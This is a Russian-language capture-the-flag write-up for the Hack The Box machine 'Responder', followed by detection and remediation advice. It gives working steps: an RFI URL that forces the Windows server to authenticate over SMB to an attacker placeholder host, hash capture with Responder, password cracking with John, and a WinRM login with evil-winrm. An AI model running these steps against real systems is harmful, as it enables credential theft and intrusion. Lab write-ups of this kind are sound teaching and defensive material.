# HTB — Responder

## 1. Краткое описание

- **Сложность:** Very Easy
- **ОС:** Windows
- **Тема:** Remote File Inclusion (RFI) → принудительная SMB-аутентификация сервера к атакующему → перехват NTLMv2-хэша → подбор пароля → вход по WinRM.

На машине работает веб-сайт `unika.htb` с параметром `?page=`, уязвимым к LFI/RFI. Через RFI сервер заставляют обратиться по SMB к машине атакующего, где Responder перехватывает NTLMv2-хэш учётной записи, от имени которой работает веб-сервер.

## 2. Разведка (nmap)

```console
$ nmap -sV <IP>
PORT   STATE SERVICE VERSION
80/tcp open  http
```

Открыт порт 80/tcp — веб-сервер. Сайт доступен по имени `unika.htb`.

## 3. Вектор атаки

### Шаг 1. Добавить имя сайта в /etc/hosts

```text
<IP>  unika.htb
```

### Шаг 2. Запустить Responder на интерфейсе VPN

```console
$ sudo responder -I tun0
[+] Poisoners:
    LLMNR                      [ON]
    NBT-NS                     [ON]
    MDNS                       [ON]
    DNS                        [ON]

[+] Servers:
    SMB server                 [ON]

[+] Generic Options:
    Responder NIC              [tun0]
    Responder IP               <ATTACKER_IP>

[*] Version: Responder 3.2.2.0
[+] Listening for events...
```

### Шаг 3. Заставить сервер обратиться к атакующему через RFI

В браузере открыть URL, где параметр `page` указывает на SMB-ресурс машины атакующего:

```text
http://unika.htb/?page=//<ATTACKER_IP>/test
```

Windows-сервер пытается открыть этот «файл» по SMB и автоматически проходит NTLM-аутентификацию на хосте атакующего.

### Шаг 4. Перехват NTLMv2-хэша

```console
[SMB] NTLMv2-SSP Client   : <IP>
[SMB] NTLMv2-SSP Username : RESPONDER\Administrator
[SMB] NTLMv2-SSP Hash     : Administrator::RESPONDER:6a303e4d1345f84e:6DA8302D29ACEB944904DF67760F9FB6:0101000000000000...
```

### Шаг 5. Подбор пароля по словарю (John the Ripper)

Хэш сохранён в `hash.txt`. Словарь `rockyou.txt` в Kali поставляется в сжатом виде, поэтому его нужно распаковать:

```console
$ sudo gunzip /usr/share/wordlists/rockyou.txt.gz
$ john --wordlist=/usr/share/wordlists/rockyou.txt hash.txt
Using default input encoding: UTF-8
Loaded 1 password hash (netntlmv2, NTLMv2 C/R [MD4 HMAC-MD5 32/64])
Will run 4 OpenMP threads
Press 'q' or Ctrl-C to abort, almost any other key for status
badminton        (Administrator)
1g 0:00:00:00 DONE (2026-12-09 02:48) 25.00g/s 102400p/s 102400c/s 102400C/s slimshady..oooooo
Session completed.
```

Пароль учётной записи `Administrator` — `badminton`, словарный и подобран менее чем за секунду.

### Шаг 6. Вход по WinRM

```console
$ evil-winrm -i <IP> -u administrator -p 'badminton'
Evil-WinRM shell v4.1

Info: Establishing connection to remote endpoint

Info: Connection successful
*Evil-WinRM* PS C:\Users\Administrator\Documents> cat C:\Users\mike\Desktop\flag.txt
ea81b7afddd03efaa0945333ed147fac
```

## 4. Флаг

Флаг лежит на рабочем столе пользователя `mike`:

```text
ea81b7afddd03efaa0945333ed147fac
```

## 5. Как обнаружить (Detection)

- **RFI/LFI в веб-логах:** запросы с параметром `page=`, содержащим UNC-пути (`//...`), `http://`, `php://`, `../`. Исходящие SMB-подключения (445/tcp) от веб-сервера к внешним адресам — сильный признак компрометации.
- **LLMNR/NBT-NS/mDNS poisoning:** появление в сети хоста, который отвечает на широковещательные запросы разрешения имён; трафик LLMNR (UDP 5355), NBT-NS (UDP 137), mDNS (UDP 5353) от неизвестных источников.
- **Аномальная NTLM-аутентификация:** события Windows Security **4624** (успешный вход) и **4625** (неудачный вход) с типом входа 3 (сетевой) и адресом источника вне доверенной сети; аутентификации на внешние IP.
- **Подбор пароля по хэшу** происходит офлайн и в логах цели не виден, но его результат виден: последующий вход по WinRM.
- **WinRM:** подключения к 5985/tcp под привилегированной учётной записью; события **WinRM Operational** (Microsoft-Windows-WinRM/Operational) и 4624 с Logon Type 3 от нетипичного источника.
- **SIEM:** корреляция «исходящий SMB от веб-сервера → NTLM-аутентификация на внешний хост → вход по WinRM под Administrator».

## 6. Как закрыть (Remediation)

- **Устранить RFI/LFI:** не передавать пользовательский ввод в функции подключения файлов; использовать whitelist допустимых страниц; отключить `allow_url_include` в PHP.
- **Запретить исходящий SMB** (445/tcp) с серверов в интернет и во внешние сети на периметровом файрволе.
- **Отключить LLMNR и NetBIOS over TCP/IP** через групповую политику (GPO), чтобы исключить poisoning.
- **Включить SMB signing** (подпись SMB-пакетов) на клиентах и серверах.
- **Сложные уникальные пароли** для привилегированных учётных записей; отказ от словарных паролей и их переиспользования.
- **LAPS** (Windows Local Administrator Password Solution) для управления паролями локальных администраторов.
- **Ограничить и мониторить WinRM:** доступ только из административного сегмента, журналирование сессий, запрет удалённого входа для встроенного Administrator, где возможно.
- **Сетевая сегментация** и принцип наименьших привилегий для учётных записей служб, от имени которых работают веб-серверы.
